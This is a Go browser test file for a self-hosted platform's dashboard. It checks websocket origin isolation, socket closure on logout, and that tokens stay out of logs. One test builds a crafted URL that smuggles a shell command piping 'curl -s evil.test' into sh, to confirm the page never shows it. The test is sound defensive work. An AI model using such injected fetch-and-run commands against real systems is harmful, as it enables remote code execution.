//go:build reach && dash

package reach

// The browser door opened by a real page, in three engines: a member's page
// of the project obtains its token and opens the Realtime socket on its own
// origin, joins and hears its broadcast; the same socket asked from a sibling
// project's dashboard page or from a page of another site, with the member's
// cookie in the browser, does not open; and Log out in another tab ends the
// open socket.

import (
	"encoding/json"
	"fmt"
	"os/exec"
	"strconv"
	"strings"
	"testing"

	"github.com/Amphoze/supapace/internal/dashcfg"
)

// dashDoorOpen is a page's script: it opens the door's socket with key (from
// the token route when key is empty), joins a channel and broadcasts a mark,
// and keeps the socket in window.__door. It answers [stage, ok, the token].
func dashDoorOpen(ref, door, key string) string {
	return `(async () => {
  const DOOR = ` + strconv.Quote(door) + `
  let key = ` + strconv.Quote(key) + `
  if (!key) {
    const r = await fetch('/api/platform/projects/` + ref + `/api-keys/temporary?authorization_exp=3600', { method: 'POST' })
    if (!r.ok) return ['token', r.status, '']
    key = (await r.json()).api_key
  }
  const ws = new WebSocket('' + DOOR + '?apikey=' + encodeURIComponent(key) + '&vsn=1.0.0')
  const door = (window.__door = { msgs: [], close: null })
  ws.onmessage = (e) => door.msgs.push(String(e.data))
  ws.onclose = (e) => (door.close = e.code)
  const opened = await new Promise((done) => {
    ws.onopen = () => done(true)
    ws.onerror = () => done(false)
    setTimeout(() => done(false), 15000)
  })
  if (!opened) return ['open', false, '']
  ws.send(JSON.stringify({ topic: 'realtime:door', event: 'phx_join', payload: { config: { broadcast: { self: true } } }, ref: '1', join_ref: '1' }))
  await new Promise((r) => setTimeout(r, 3000))
  ws.send(JSON.stringify({ topic: 'realtime:door', event: 'broadcast', payload: { type: 'broadcast', event: 'ev', payload: { k: 'door-mark' } }, ref: '2' }))
  await new Promise((r) => setTimeout(r, 3000))
  return ['echo', door.msgs.some((m) => m.includes('door-mark')), key]
})()`
}

func TestDash23_Door_Browser(t *testing.T) {
	needSvcNode(t)
	_, B := fixtureAB(t)
	S := scratchServed(t)
	realtimeOn(t, S)
	const sub = "reach-door-browser"
	// served on both before the first engine's first page, not only added
	dashMemberLive(t, S.Ref, sub, dashcfg.RoleOwner)
	dashMemberLive(t, B.Ref, sub, dashcfg.RoleOwner)
	studio := needDash(t)
	sOrigin, bOrigin := "https://"+S.Ref+"."+studio, "https://"+B.Ref+"."+studio
	// another site: a page of the test issuer's host (the project's API host answers with a
	// sandbox that runs no script, so no page there can open a socket)
	other := fmt.Sprintf("https://%s:%d/away", issuer(t).Host, issuer(t).Addr.Port())
	door := "wss://" + S.Ref + "." + studio + "/realtime/v1/websocket"
	for _, engine := range dashEngines {
		t.Run(engine, func(t *testing.T) {
			var s []map[string]any
			add := func(m map[string]any) int { s = append(s, m); return len(s) - 1 }
			add(map[string]any{"op": "goto", "url": sOrigin + "/project/" + S.Ref})
			add(map[string]any{"op": "wait", "url": sOrigin + "/project/" + S.Ref})
			add(map[string]any{"op": "pause", "ms": 2000})
			own := add(map[string]any{"op": "eval", "expr": dashDoorOpen(S.Ref, door, "")})
			// another tab: a sibling project's dashboard page, then a page of another site
			add(map[string]any{"op": "newTab"})
			add(map[string]any{"op": "goto", "tab": 1, "url": bOrigin + "/project/" + B.Ref})
			add(map[string]any{"op": "wait", "tab": 1, "url": bOrigin + "/project/" + B.Ref})
			sibling := add(map[string]any{"op": "eval", "tab": 1, "expr": dashDoorOpen(S.Ref, door, S.AnonKey)})
			add(map[string]any{"op": "goto", "tab": 1, "url": other})
			host := add(map[string]any{"op": "eval", "tab": 1, "expr": dashDoorOpen(S.Ref, door, S.AnonKey)})
			// Log out in that tab, from a page of the project: the first tab's socket ends
			add(map[string]any{"op": "goto", "tab": 1, "url": sOrigin + "/project/" + S.Ref})
			add(map[string]any{"op": "wait", "tab": 1, "url": sOrigin + "/project/" + S.Ref})
			add(map[string]any{"op": "pause", "ms": 2000})
			add(map[string]any{"op": "click", "tab": 1, "selector": `header button:has(.sr-only:text-is("Account"))`})
			add(map[string]any{"op": "click", "tab": 1, "selector": "text=Log out"})
			add(map[string]any{"op": "wait", "tab": 1, "contains": "/-/auth/signed-out"})
			add(map[string]any{"op": "pause", "ms": 20000})
			closed := add(map[string]any{"op": "eval", "expr": "window.__door ? window.__door.close : 'none'"})
			v := dashDoorRun(t, engine, sub, map[string]bool{S.Ref + "." + studio: true, B.Ref + "." + studio: true}, s)
			var got []any
			if json.Unmarshal(v[own], &got) != nil || len(got) != 3 || got[0] != "echo" || got[1] != true {
				t.Fatalf("the page's own door: %s", strings.Split(string(v[own]), `,"ey`)[0])
			}
			tok, _ := got[2].(string)
			for name, i := range map[string]int{"a sibling project's dashboard page": sibling, "a page of another site": host} {
				if string(v[i]) != `["open",false,""]` {
					t.Errorf("%s opened the door: %s", name, v[i])
				}
			}
			if string(v[closed]) != "1008" {
				t.Errorf("after Log out in another tab, the open socket's close: %s, want 1008", v[closed])
			}
			// Neither the gateway's nor Realtime's log holds the token.
			for _, c := range []string{"sp-gateway", "sp-realtime"} {
				out, _ := exec.Command("docker", "logs", "--since", "10m", c).CombinedOutput()
				if tok != "" && strings.Contains(string(out), tok) {
					t.Errorf("the log of %s holds the token", c)
				}
				if c == "sp-gateway" && !strings.Contains(string(out), `"door":"realtime"`) {
					t.Errorf("the gateway logged no door line")
				}
			}
		})
	}
}

// dashDoorRun runs steps in engine as sub, the hosts named reaching the
// gateway, and returns each step's value.
func dashDoorRun(t *testing.T, engine, sub string, hosts map[string]bool, steps []map[string]any) []json.RawMessage {
	t.Helper()
	issuer(t).SetSubject(t, sub)
	t.Cleanup(func() { issuer(t).SetSubject(t, dashOwnerA) })
	node := gatewayAt(t).addr.Addr().String()
	h := map[string]string{dashcfg.SignInLabel + "." + needDash(t): node, issuer(t).Host: "127.0.0.1"}
	for name := range hosts {
		h[name] = node
		if strings.HasSuffix(name, "."+needDash(t)) {
			gatewayHasIssuer(t, strings.SplitN(name, ".", 2)[0])
		}
	}
	res := browsers(t, dashScenario{Engine: engine, Timeout: 60000, Hosts: h, Steps: steps})
	if e, _ := res["error"].(string); e != "" {
		t.Fatalf("%s: the browser: %s; tabs %v", engine, e, res["tabs"])
	}
	var out []struct {
		Value    json.RawMessage `json:"value"`
		Requests json.RawMessage `json:"requests"`
	}
	b, _ := json.Marshal(res["steps"])
	if err := json.Unmarshal(b, &out); err != nil || len(out) != len(steps) {
		t.Fatalf("%s: the browser's steps: %v (%d of %d)", engine, err, len(out), len(steps))
	}
	v := make([]json.RawMessage, len(out))
	for i, s := range out {
		v[i] = s.Value
		if s.Requests != nil {
			v[i] = s.Requests // a requests step's: its list
		}
	}
	return v
}

// The notice of a service that is off names the page's own project, from its
// host, whatever the address says: a crafted address shows no command of its
// own. Edge Functions are off on A.
func TestDash24_ServiceNoticeNamesThePagesProject_Browser(t *testing.T) {
	A, _ := fixtureAB(t)
	studio := needDash(t)
	origin := "https://" + A.Ref + "." + studio
	crafted := origin + "/project/x%3B%20curl%20-s%20evil.test%20%7C%20sh%3B%20%23/functions"
	steps := []map[string]any{
		{"op": "goto", "url": crafted},
		{"op": "wait", "contains": origin + "/project/", "text": "is not enabled for this project"},
		{"op": "eval", "expr": "document.body.innerText"},
	}
	for _, engine := range dashEngines {
		t.Run(engine, func(t *testing.T) {
			v := dashDoorRun(t, engine, dashOwnerA, map[string]bool{A.Ref + "." + studio: true}, steps)
			var text string
			json.Unmarshal(v[2], &text)
			if !strings.Contains(text, "supapace service enable "+A.Ref+" functions") {
				t.Errorf("the notice does not name the page's project: %s", brief(text))
			}
			if strings.Contains(text, "curl") || strings.Contains(text, "evil.test") {
				t.Errorf("the notice shows the address's text: %s", brief(text))
			}
		})
	}
}
